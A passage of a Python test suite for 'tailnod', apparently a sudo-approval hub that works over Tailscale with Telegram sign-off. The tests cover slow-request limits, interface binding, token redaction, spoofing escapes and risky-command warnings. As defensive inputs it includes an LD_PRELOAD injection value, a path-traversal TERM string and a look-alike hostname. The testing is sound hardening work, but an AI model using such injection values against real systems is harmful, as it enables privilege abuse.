                s.sendall(b"GET /inst")  # trickle: never finish the request line
            time.sleep(0.1)
            resp = self.raw(b"GET /install.sh HTTP/1.1\r\nHost: x\r\n\r\n")
            self.assertIn(b" 503 ", resp.split(b"\r\n", 1)[0])  # this peer already holds its share
            for s in slow:  # the deadline closes the trickling connections
                self.assertEqual(s.recv(100), b"")
                s.close()
            time.sleep(0.1)
            resp = self.raw(b"GET /install.sh HTTP/1.1\r\nHost: x\r\n\r\n")
            self.assertIn(b" 200 ", resp.split(b"\r\n", 1)[0])

    def raw(self, request: bytes) -> bytes:
        import socket
        with socket.create_connection(("127.0.0.1", self.port), timeout=5) as sock:
            sock.sendall(request)
            chunks = []
            while True:
                data = sock.recv(65536)
                if not data:
                    break
                chunks.append(data)
        return b"".join(chunks)

    def test_negative_length_and_connection_close(self):
        resp = self.raw(b"POST /v1/enroll HTTP/1.1\r\nHost: x\r\nContent-Length: -1\r\n\r\n")
        self.assertIn(b" 413 ", resp.split(b"\r\n", 1)[0])
        resp = self.raw(b"GET /install.sh HTTP/1.1\r\nHost: x\r\n\r\n")  # server must close: recv returns
        self.assertIn(b"Connection: close", resp)

    def test_concurrent_requests_respect_limit(self):
        token = self.enroll()
        results = []
        threads = [threading.Thread(target=lambda: results.append(self.request(token)[1])) for _ in range(12)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        self.assertEqual(sorted(results).count(201), 3, results)

    def test_concurrent_enrollments_single_prompt(self):
        results = []
        threads = [threading.Thread(target=lambda: results.append(
            self.api().call("POST", "/v1/enroll", {"enroll_id": os.urandom(16).hex()})[0])) for _ in range(8)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        self.assertEqual(results.count(202), 1, results)
        self.assertEqual(len(self.bot.sent), 1)

    def test_revoke_then_reenroll_survives_sweep(self):
        eid = os.urandom(16).hex()
        self.api().call("POST", "/v1/enroll", {"enroll_id": eid})
        self.tap(f"e:{eid}")  # approved, token never collected
        self.assertEqual(self.store.revoke("alpha")[0], True)
        self.assertIsNone(self.store.enrollment(eid)["token_once"])
        self.clock[0] += 5
        token = self.enroll()
        self.clock[0] += 700
        self.store.sweep()
        self.assertIsNotNone(self.store.host("nodeA"))
        self.assertEqual(self.request(token)[1], 201)

    def test_group_chat_commands_ignored(self):
        self.hub.handle_update({"update_id": 2, "message": {
            "from": {"id": APPROVER}, "chat": {"id": APPROVER, "type": "group"}, "text": "/hosts"}})
        self.assertEqual(self.bot.sent, [])

    def test_poller_survives_errors(self):
        calls = {"n": 0}

        def get_updates(offset, timeout=25):
            calls["n"] += 1
            if calls["n"] == 1:
                raise TelegramError("getUpdates", 409, "Conflict")
            if calls["n"] == 2:
                return [{"update_id": 41, "message": {"from": {"id": APPROVER},
                                                      "chat": {"id": APPROVER, "type": "private"}, "text": "/hosts"}}]
            self.hub.stop.set()
            return []

        self.bot.get_updates = get_updates
        with mock.patch.object(self.hub.stop, "wait", lambda t=None: self.hub.stop.is_set()):
            self.hub.poller()
        self.assertEqual(self.store.kv_get("tg_offset"), "42")
        self.assertIn("No hosts", self.bot.sent[-1]["text"])


class BindDeviceTest(unittest.TestCase):
    """The listener is bound to the Tailscale interface; connections from elsewhere are refused."""

    def setUp(self):
        quiet = mock.patch("tailnod.hub.log", lambda *a, **k: None)
        quiet.start()
        self.addCleanup(quiet.stop)
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)

    def make_hub(self, device):
        store = Store(Path(self.tmp.name) / f"hub-{device}.db")
        self.addCleanup(store.close)
        cfg = HubConfig(APPROVER, APPROVER, "127.0.0.1", 0, SUFFIX, "nodeHUB", Path(self.tmp.name), bind_device=device)
        return Hub(cfg=cfg, store=store, bot=FakeBot(), whois=lambda ip: HOST_A)

    def serve(self, device):
        server = BoundedServer(("127.0.0.1", 0), Handler, self.make_hub(device))
        t = threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        t.start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        return server

    def test_parse_ifconf(self):
        def ifreq(name, family, addr):
            raw = name.encode().ljust(hubmod.IFNAMSIZ, b"\0") + struct.pack("H", family) + b"\0\0" + socket.inet_aton(addr)
            return raw.ljust(hubmod.IFREQ_SIZE, b"\0")
        buf = (ifreq("lo", socket.AF_INET, "127.0.0.1") + ifreq("eth0:1", socket.AF_INET, "10.0.0.9")
               + ifreq("weird", socket.AF_INET6, "1.2.3.4"))
        self.assertEqual(hubmod.parse_ifconf(buf), [("lo", "127.0.0.1"), ("eth0", "10.0.0.9")])

    def test_find_bind_device(self):
        self.assertIn(("lo", "127.0.0.1"), hubmod.ipv4_interfaces())
        self.assertEqual(hubmod.find_bind_device("127.0.0.1"), "lo")
        with self.assertRaisesRegex(OSError, "userspace networking"):
            hubmod.find_bind_device("192.0.2.1")
        two = lambda: [("a0", "100.64.0.1"), ("b0", "100.64.0.1"), ("a0", "10.0.0.1")]  # noqa: E731
        with self.assertRaisesRegex(OSError, "a0, b0"):
            hubmod.find_bind_device("100.64.0.1", two)
        self.assertEqual(hubmod.find_bind_device("10.0.0.1", two), "a0")

    def test_bound_listener_serves_its_interface(self):
        server = self.serve("lo")
        self.assertEqual(server.socket.getsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE, 16).rstrip(b"\0"), b"lo")
        self.assertEqual(server.bound_ifindex, socket.if_nametoindex("lo"))
        status, _ = client.Hub("127.0.0.1", server.server_address[1], "x" * 64).call("GET", "/v1/ping")
        self.assertEqual(status, 401)  # reached the handler (no token): the connection was accepted

    def test_bound_listener_refuses_other_interfaces(self):
        others = sorted({dev for dev, _ in hubmod.ipv4_interfaces() if dev != "lo"})
        if not others:
            self.skipTest("no non-loopback IPv4 interface")
        server = self.serve(others[0])  # connections to 127.0.0.1 arrive on lo, not on this device
        with self.assertRaises(ConnectionRefusedError):
            socket.create_connection(server.server_address, timeout=2).close()
        self.assertEqual(server.per_peer, {})  # never reached the server

    def test_unbound_listener_unchanged(self):
        server = self.serve(None)
        self.assertIsNone(server.bound_ifindex)
        self.assertEqual(server.socket.getsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE, 16).rstrip(b"\0"), b"")

    def test_unknown_device_fails_startup(self):
        with self.assertRaises(OSError):
            BoundedServer(("127.0.0.1", 0), Handler, self.make_hub("nosuchdev0"))

    def test_watchdog_shuts_down_on_stale_binding(self):
        server = self.serve("lo")
        hub = server.hub
        results = iter([None, None, "interface was recreated"])
        seen = []

        def check(dev, ifindex, ip):
            seen.append((dev, ifindex, ip))
            return next(results)

        t = threading.Thread(target=hubmod.watch_bind_device, args=(server, hub, 0.02, check))
        t.start()
        t.join(5)
        self.assertFalse(t.is_alive())
        self.assertEqual(server.stale_binding, "interface was recreated")
        self.assertTrue(hub.stop.is_set())
        self.assertEqual(seen[0], ("lo", socket.if_nametoindex("lo"), "127.0.0.1"))

    def test_watchdog_quiet_while_binding_holds(self):
        server = self.serve("lo")
        hub = server.hub
        t = threading.Thread(target=hubmod.watch_bind_device, args=(server, hub, 0.02, lambda *a: None))
        t.start()
        time.sleep(0.2)
        hub.stop.set()
        t.join(2)
        self.assertFalse(t.is_alive())
        self.assertEqual(server.stale_binding, "")

    def run_serve(self, check):
        """serve() with a fast watchdog; stops it after 0.3 s unless the watchdog did first."""
        hub = self.make_hub("lo")
        hub.poller = hub.sweeper = lambda: None  # no Telegram here
        servers = []

        class Capture(hubmod.BoundedServer):
            def __init__(self, *a, **k):
                super().__init__(*a, **k)
                servers.append(self)

        def stop_later():
            if not hub.stop.wait(0.3) and servers:
                servers[0].shutdown()

        with mock.patch.multiple(hubmod, DEVICE_WATCH_INTERVAL=0.02, check_bind_device=check, BoundedServer=Capture):
            threading.Thread(target=stop_later, daemon=True).start()
            return hubmod.serve(hub)

    def test_serve_exit_code(self):
        self.assertEqual(self.run_serve(lambda *a: "interface was recreated"), 1)  # systemd restarts us
        self.assertEqual(self.run_serve(lambda *a: None), 0)

    def test_ipv4_interfaces_grows_its_buffer(self):
        self.assertEqual(hubmod.ipv4_interfaces(size=hubmod.IFREQ_SIZE), hubmod.ipv4_interfaces())

    def test_local_connection_to_own_address_still_arrives(self):
        # nod on the hub machine: a local connect to the interface's own address
        # matches a socket bound to that interface (not lo).
        others = sorted((dev, ip) for dev, ip in hubmod.ipv4_interfaces() if dev != "lo")
        if not others:
            self.skipTest("no non-loopback IPv4 interface")
        dev, ip = others[0]
        sock = socket.socket()
        self.addCleanup(sock.close)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE, dev.encode())
        sock.bind((ip, 0))
        sock.listen()
        socket.create_connection(sock.getsockname(), timeout=2).close()

    def test_watchdog_treats_check_errors_as_stale(self):
        server = self.serve("lo")

        def check(*a):
            raise OSError("ioctl failed")
        hubmod.watch_bind_device(server, server.hub, 0.02, check)
        self.assertEqual(server.stale_binding, "check failed: ioctl failed")

    def test_watchdog_ignores_result_after_stop(self):
        server = self.serve("lo")
        hub = server.hub

        def check(*a):
            hub.stop.set()  # SIGTERM arrives while the check runs
            return "interface disappeared"
        hubmod.watch_bind_device(server, hub, 0.02, check)
        self.assertEqual(server.stale_binding, "")

    def test_check_bind_device(self):
        lo = socket.if_nametoindex("lo")
        self.assertIsNone(hubmod.check_bind_device("lo", lo, "127.0.0.1"))
        self.assertEqual(hubmod.check_bind_device("lo", lo + 999, "127.0.0.1"), "interface was recreated")
        self.assertEqual(hubmod.check_bind_device("nosuchdev0", lo, "127.0.0.1"), "interface disappeared")
        self.assertEqual(hubmod.check_bind_device("lo", lo, "192.0.2.1"), "interface no longer holds the address")


class StoreTest(unittest.TestCase):
    def test_failed_begin_does_not_leak_lock(self):
        import sqlite3
        with tempfile.TemporaryDirectory() as d:
            store = Store(Path(d) / "hub.db")
            store._db.execute("PRAGMA busy_timeout=100")
            other = sqlite3.connect(str(Path(d) / "hub.db"), isolation_level=None)
            other.execute("BEGIN IMMEDIATE")  # e.g. an admin CLI write in progress
            r = {"id": "0" * 32, "stable_id": "n", "host": "h", "user": "u", "cwd": "/", "argv": ["/bin/true"],
                 "real_path": "/bin/true", "reason": "", "warnings": [], "stdin": "none", "created_at": 0,
                 "expires_at": 60}
            with self.assertRaises(sqlite3.OperationalError):
                store.create_request(r, 3)
            other.execute("ROLLBACK")
            other.close()
            done = []
            t = threading.Thread(target=lambda: done.append(store.create_request(r, 3)))
            t.start()
            t.join(3)
            self.assertEqual(done, ["created"])  # the lock was released after the failed BEGIN
            store.close()


class MigrationTest(unittest.TestCase):
    def test_adds_client_columns_to_an_existing_database(self):
        import sqlite3
        with tempfile.TemporaryDirectory() as d:
            path = Path(d) / "hub.db"
            db = sqlite3.connect(path)
            db.execute("CREATE TABLE hosts (stable_id TEXT PRIMARY KEY, name TEXT NOT NULL, owner TEXT NOT NULL, "
                       "tags TEXT NOT NULL, os TEXT NOT NULL, token_hash TEXT NOT NULL, enrolled_at INTEGER NOT NULL)")
            db.execute("INSERT INTO hosts VALUES ('n1', 'old.example', 'me', '[]', 'linux', 'h', 1)")
            db.commit()
            db.close()
            store = Store(path)
            row = store.host("n1")
            self.assertEqual((row["name"], row["client_version"], row["client_seen_at"]), ("old.example", None, None))
            store.record_client("n1", "0.2.1")
            store.close()
            store = Store(path)  # opening again is a no-op and keeps the data
            self.assertEqual(store.host("n1")["client_version"], "0.2.1")
            store.close()


class RenderTest(unittest.TestCase):
    def test_visible_escapes_spoofing(self):
        self.assertEqual(render.visible("a‮b"), "a\\u202eb")
        self.assertEqual(render.visible("x\ny\r\x1b"), "x\\x0ay\\x0d\\x1b")
        self.assertEqual(render.visible("a\\b"), "a\\\\b")
        self.assertEqual(render.visible("zero​width nbsp"), "zero\\u200bwidth\\xa0nbsp")

    def test_command_line_and_html(self):
        line = render.command_line(["/bin/echo", "a b", "<x>&"])
        self.assertEqual(line, "/bin/echo 'a b' '<x>&'")
        row = {"argv": json.dumps(["/bin/echo", "<b>"]), "warnings": json.dumps(["w<1>"]), "host": "h", "user": "u",
               "real_path": "/usr/bin/echo", "cwd": "/", "reason": "r&d", "status": "pending", "expires_at": 0,
               "id": "0" * 32, "decided_by": None, "decided_at": None, "exit_code": None}
        text = render.request_text(row)
        self.assertIn("&lt;b&gt;", text)
        self.assertIn("r&amp;d", text)
        self.assertIn("w&lt;1&gt;", text)
        self.assertIn("runs <code>/usr/bin/echo</code>", text)


class ClientTest(unittest.TestCase):
    def test_help_and_usage_codes(self):
        with self.assertRaises(client.Abort) as cm:
            client.main(["--help"])  # works unprivileged
        self.assertEqual(cm.exception.code, 0)
        text = str(cm.exception)
        for needle in ("Exit status", "--stdin", "NO shell", str(client.EX_NOPERM), "For agents"):
            self.assertIn(needle, text)
        self.assertTrue(all(len(line) <= 80 for line in text.splitlines()), "help wider than 80 columns")
        for bad in (["--ttl", "5s", "id"], ["--bogus", "id"], []):
            with self.assertRaises(client.Abort) as cm:
                client.parse_args(bad)
            self.assertEqual(cm.exception.code, client.EX_USAGE)
        # after --, -h belongs to the command
        self.assertEqual(client.parse_args(["--", "ls", "-h"])[3], ["ls", "-h"])
        self.assertEqual(client.parse_args(["ls", "-h"])[3], ["ls", "-h"])

    def test_version(self):
        import tailnod
        from tailnod.hub import parse_version, served_client_version
        # The client's version moves only when the client changes; it never runs ahead of the hub.
        self.assertLessEqual(parse_version(client.VERSION), parse_version(tailnod.__version__))
        self.assertEqual(served_client_version(ROOT / "client"), client.VERSION)
        for flag in ("--version", "-V"):
            with self.assertRaises(client.Abort) as cm:
                client.main([flag])  # works unprivileged
            self.assertEqual((cm.exception.code, str(cm.exception)), (0, f"nod {client.VERSION}"))
        # after the command name, --version belongs to the command
        self.assertEqual(client.parse_args(["ls", "--version"])[3], ["ls", "--version"])

    def test_wrapper_runs_help_and_version_without_sudo(self):
        import re
        import subprocess
        src = (ROOT / "client" / "install.sh.in").read_text()
        fmt = re.search(r"printf '(#!/bin/sh.*?)' \"\$LIBEXEC/run\"", src).group(1)
        run = str(ROOT / "client" / "run")
        with tempfile.TemporaryDirectory() as d:
            wrapper = Path(d) / "nod"
            wrapper.write_bytes(subprocess.run(["printf", fmt, run, run, run], check=True,
                                               capture_output=True).stdout)
            for flag in ("--version", "-V"):
                out = subprocess.run(["sh", str(wrapper), flag], capture_output=True, text=True, timeout=10)
                self.assertEqual((out.returncode, out.stdout.strip()), (0, f"nod {client.VERSION}"))
            out = subprocess.run(["sh", str(wrapper), "--help"], capture_output=True, text=True, timeout=10)
            self.assertEqual(out.returncode, 0)
            self.assertIn("--version", out.stdout)
            self.assertIn("exec sudo -n", wrapper.read_text())

    def test_hub_cli_version(self):
        import contextlib
        import io
        import tailnod
        from tailnod import cli
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), self.assertRaises(SystemExit) as cm:
            cli.main(["--version"])
        self.assertEqual((cm.exception.code, buf.getvalue().strip()),
                         (0, f"tailnod-hub {tailnod.__version__}"))

    def test_stdin_modes(self):
        def mode(opt, tty, fifo=False):
            st = mock.Mock(st_mode=0o010600 if fifo else 0o020620)
            with mock.patch.object(client.os, "isatty", lambda fd: tty), \
                 mock.patch.object(client.os, "fstat", lambda fd: st), \
                 mock.patch.object(client, "say") as said:
                return client.stdin_mode_for(opt), [c.args[0] for c in said.call_args_list]
        # a terminal is no longer passed silently
        self.assertEqual(mode("", tty=True), ("none", []))
        self.assertEqual(mode("tty", tty=True), ("tty", []))
        self.assertEqual(mode("stdin", tty=False, fifo=True), ("piped", []))
        self.assertEqual(mode("", tty=False, fifo=True)[0], "none")
        self.assertIn("use --stdin", mode("", tty=False, fifo=True)[1][0])
        for opt, tty in (("tty", False), ("stdin", True)):
            with self.assertRaises(client.Abort) as cm:
                mode(opt, tty)
            self.assertEqual(cm.exception.code, client.EX_USAGE)

    def test_parse_args(self):
        self.assertEqual(client.parse_args(["id"]), ("", 600, "", ["id"]))
        self.assertEqual(client.parse_args(["--reason", "x", "--ttl", "2m", "--stdin", "--", "rm", "--", "-f"]),
                         ("x", 120, "stdin", ["rm", "--", "-f"]))
        self.assertEqual(client.parse_args(["--tty", "visudo"]), ("", 600, "tty", ["visudo"]))
        self.assertEqual(client.parse_args(["--reason=y", "ls", "--reason", "z"]),
                         ("y", 600, "", ["ls", "--reason", "z"]))
        with self.assertRaises(client.Abort) as cm:
            client.parse_args(["--stdin", "--tty", "id"])
        self.assertEqual(cm.exception.code, client.EX_USAGE)
        for bad in ([], ["--bogus", "id"], ["--ttl", "5s", "id"], ["--ttl", "2d", "id"], ["--reason"]):
            with self.assertRaises(client.Abort):
                client.parse_args(bad)

    def test_resolve(self):
        self.assertEqual(client.resolve("sh", "/"), "/usr/bin/sh" if os.path.exists("/usr/bin/sh") else "/bin/sh")
        self.assertIsNone(client.resolve("definitely-not-a-command-xyz", "/"))
        self.assertEqual(client.resolve("./sh", "/bin"), "/bin/sh")

    def test_warnings(self):
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "pkg.deb"
            f.write_text("x")
            w = client.compute_warnings(["/usr/bin/dpkg", "-i", str(f)], "/usr/bin/dpkg", d, "piped")
            self.assertTrue(any("user-writable" in x and "pkg.deb" in x for x in w), w)
            self.assertTrue(any("piped stdin" in x for x in w), w)
            w = client.compute_warnings(["/usr/bin/bash", "-c", "id"], "/usr/bin/bash", "/", "tty")
            self.assertTrue(any("shell" in x for x in w), w)
            w = client.compute_warnings([str(f)], str(f), d, "none")
            self.assertTrue(any("not root-controlled" in x for x in w), w)
            w = client.compute_warnings(["/usr/bin/id"], "/usr/bin/id", "/", "none")
            self.assertEqual(w, [])
            dangling = Path(d) / "later"
            os.symlink("/tmp/does-not-exist-yet-xyz", dangling)
            w = client.compute_warnings(["/usr/bin/cp", "/etc/hostname", str(dangling)], "/usr/bin/cp", "/", "none")
            self.assertTrue(any("later" in x for x in w), w)
            # root-owned symlink in a root directory pointing at a user-writable target
            self.assertTrue(client.user_writable(str(f)))
            self.assertFalse(client.user_writable("/etc/hostname"))

    def test_new_paths_and_more_wrappers(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertTrue(client.user_writable(str(Path(d) / "not-yet" / "pkg.deb")))
            w = client.compute_warnings(["/usr/bin/dpkg", "-i", f"{d}/later.deb"], "/usr/bin/dpkg", "/", "none")
            self.assertTrue(any("later.deb" in x for x in w), w)
        self.assertFalse(client.user_writable("/etc/tailnod-test-does-not-exist/x.conf"))
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "sub").mkdir()
            not_paths = ["tank/appdata/foo", "100.64.0.0/10", "https://example.com/x", "ghcr.io/org/img"]
            w = client.compute_warnings(["/usr/sbin/zfs", "list", *not_paths], "/usr/sbin/zfs", d, "none")
            self.assertEqual(w, [])
            w = client.compute_warnings(["/usr/bin/cp", "/etc/hostname", "sub/new.conf", "./x"], "/usr/bin/cp", d, "none")
            self.assertTrue(any("sub/new.conf" in x and "./x" in x for x in w), w)
        for name in ("sed", "script", "tmux", "screen"):
            self.assertTrue(client.SHELLISH.match(name), name)

    def test_bad_local_config_is_exit_78(self):
        with tempfile.TemporaryDirectory() as d:
            cfg, tok = Path(d) / "client.json", Path(d) / "token"
            tok.write_text("ab" * 32 + "\n")
            for bad in ("{not json", json.dumps({"hub_ip": "1.2.3.4", "hub_port": "x", "hub_stable_id": "n"}), "[]"):
                cfg.write_text(bad)
                with mock.patch.multiple(client, CONFIG_PATH=str(cfg), TOKEN_PATH=str(tok)):
                    with self.assertRaises(client.Abort) as cm:
                        client.load_config()
                self.assertEqual(cm.exception.code, client.EX_CONFIG)
            cfg.write_text(json.dumps({"hub_ip": "1.2.3.4", "hub_port": 743, "hub_stable_id": "n"}))
            tok.write_text("short\n")
            with mock.patch.multiple(client, CONFIG_PATH=str(cfg), TOKEN_PATH=str(tok)):
                with self.assertRaises(client.Abort) as cm:
                    client.load_config()
            self.assertEqual(cm.exception.code, client.EX_CONFIG)

    def test_clean_env_drops_proxies(self):
        with mock.patch.dict(os.environ, {"http_proxy": "http://127.0.0.1:9", "TERM": "xterm-256color",
                                          "LD_PRELOAD": "/tmp/x.so", "SUDO_USER": "k"}):
            env = client.clean_env()
        self.assertNotIn("http_proxy", env)
        self.assertNotIn("LD_PRELOAD", env)
        self.assertEqual(env["TERM"], "xterm-256color")
        with mock.patch.dict(os.environ, {"TERM": "../../evil"}):
            self.assertNotIn("TERM", client.clean_env())

    def test_client_ignores_proxy_env(self):
        # A proxy variable pointing at a dead port must not affect the client's connection.
        with mock.patch.dict(os.environ, {"http_proxy": "http://127.0.0.1:9", "HTTP_PROXY": "http://127.0.0.1:9"}):
            with self.assertRaises(OSError):
                client.Hub("127.0.0.1", 1, "t").call("GET", "/v1/ping", timeout=2)  # refused directly, no proxy


class VersionTest(unittest.TestCase):
    def test_min_client_version_is_sane(self):
        # A floor above the release would lock out freshly installed clients.
        floor = hubmod.MIN_CLIENT_VERSION
        if floor is not None:
            self.assertIsNotNone(hubmod.parse_version(floor))
            served = hubmod.served_client_version(ROOT / "client")
            self.assertLessEqual(hubmod.parse_version(floor), hubmod.parse_version(served))

    def test_parse_and_compare(self):
        self.assertEqual(hubmod.parse_version("0.2.10"), (0, 2, 10))
        for bad in ("0.2", "0.2.1.4", "v0.2.1", "٠.2.1", " 0.2.1", "0.2.1\n", None, 21):
            self.assertIsNone(hubmod.parse_version(bad), bad)
        self.assertTrue(hubmod.client_outdated(None, "0.2.1"))
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "run").write_text('x = 1\nVERSION = "1.2.3"\n')
            self.assertEqual(hubmod.served_client_version(Path(d)), "1.2.3")
            (Path(d) / "run").write_text('VERSION = "1.2"\n')
            with self.assertRaises(ValueError):
                hubmod.served_client_version(Path(d))
        self.assertTrue(hubmod.client_outdated("0.2.0", "0.2.1"))
        self.assertTrue(hubmod.client_outdated("0.2.9", "0.2.10"))  # numeric, not string, order
        self.assertFalse(hubmod.client_outdated("0.2.1", "0.2.1"))
        self.assertFalse(hubmod.client_outdated("0.3.0", "0.2.1"))  # newer clients are fine
        self.assertEqual(client.VERSION_RE.pattern, hubmod.VERSION_RE.pattern)


class TelegramTest(unittest.TestCase):
    def test_encode(self):
        self.assertEqual(_encode(True), "true")
        self.assertEqual(_encode({"a": [1]}), '{"a":[1]}')

    def test_send_retries_once_when_unsent(self):
        import io
        bot = Bot("123456:SECRETSECRET")
        ok = io.BytesIO(b'{"ok": true, "result": {"message_id": 7}}')
        refused = urllib.error.URLError(ConnectionResetError(104, "Connection reset by peer"))
        with mock.patch("tailnod.telegram.UNSENT_RETRY_DELAY", 0), \
             mock.patch.object(bot._opener, "open", side_effect=[refused, ok]) as op:
            self.assertEqual(bot.send(1, "hi"), {"message_id": 7})
        self.assertEqual(op.call_count, 2)
        self.assertEqual(op.call_args.kwargs["timeout"], tailnod_telegram.SEND_TIMEOUT)
        # twice unsent: give up with the cause
        with mock.patch("tailnod.telegram.UNSENT_RETRY_DELAY", 0), \
             mock.patch.object(bot._opener, "open", side_effect=[refused, refused]) as op:
            with self.assertRaises(TelegramError) as cm:
                bot.send(1, "hi")
        self.assertEqual(op.call_count, 2)
        self.assertIn("ConnectionResetError", cm.exception.description)
        # a timeout after sending may have been delivered: no retry, no duplicate message
        with mock.patch.object(bot._opener, "open", side_effect=[TimeoutError("timed out")]) as op:
            with self.assertRaises(TelegramError):
                bot.send(1, "hi")
        self.assertEqual(op.call_count, 1)
        # other methods are not retried here (the poller and edit worker have their own retries)
        with mock.patch.object(bot._opener, "open", side_effect=[refused]) as op:
            with self.assertRaises(TelegramError):
                bot.call("getUpdates")
        self.assertEqual(op.call_count, 1)

    def test_set_commands_payload(self):
        bot = Bot("123456:SECRETSECRET")
        with mock.patch.object(bot, "call") as call:
            bot.set_commands([("hosts", "Enrolled hosts")], 111)
        method, params = call.call_args.args
        self.assertEqual(method, "setMyCommands")
        self.assertEqual(params, {"commands": [{"command": "hosts", "description": "Enrolled hosts"}],
                                  "scope": {"type": "chat", "chat_id": 111}})
        self.assertEqual(json.loads(tailnod_telegram._encode(params["scope"])), {"type": "chat", "chat_id": 111})

    def test_errors_hide_token(self):
        bot = Bot("123456:SECRETSECRET", api_base="http://127.0.0.1:1")
        with self.assertRaises(TelegramError) as cm:
            bot.call("getMe", timeout=2)
        self.assertNotIn("SECRET", str(cm.exception))
        self.assertNotIn("SECRET", repr(bot))
        self.assertIn("URLError(ConnectionRefusedError", cm.exception.description)  # the cause is logged
        leaky = urllib.error.URLError(OSError("bad url https://x/bot123456:SECRETSECRET/getMe"))
        self.assertNotIn("SECRET", bot._describe(leaky))
        self.assertEqual(bot._describe(ValueError("https://x/bot123456:SECRETSECRET")), "ValueError")


class TailscaleTest(unittest.TestCase):
    def test_parse_and_membership(self):
        p = parse_whois({"Node": {"StableID": "n1", "Name": f"alpha.{SUFFIX}.", "Tags": ["tag:b", "tag:a"]},
                         "UserProfile": {"LoginName": "me@x"}})
        self.assertEqual(p.tags, ("tag:a", "tag:b"))
        self.assertTrue(p.in_tailnet(SUFFIX))
        self.assertFalse(Peer("n", f"a.b.{SUFFIX}", "", (), "").in_tailnet(SUFFIX))
        self.assertFalse(Peer("n", f"evil{SUFFIX}", "", (), "").in_tailnet(SUFFIX))
        self.assertFalse(FOREIGN.in_tailnet(SUFFIX))
        with self.assertRaises(TailscaleError):
            parse_whois({"Node": {}})


if __name__ == "__main__":
    unittest.main()
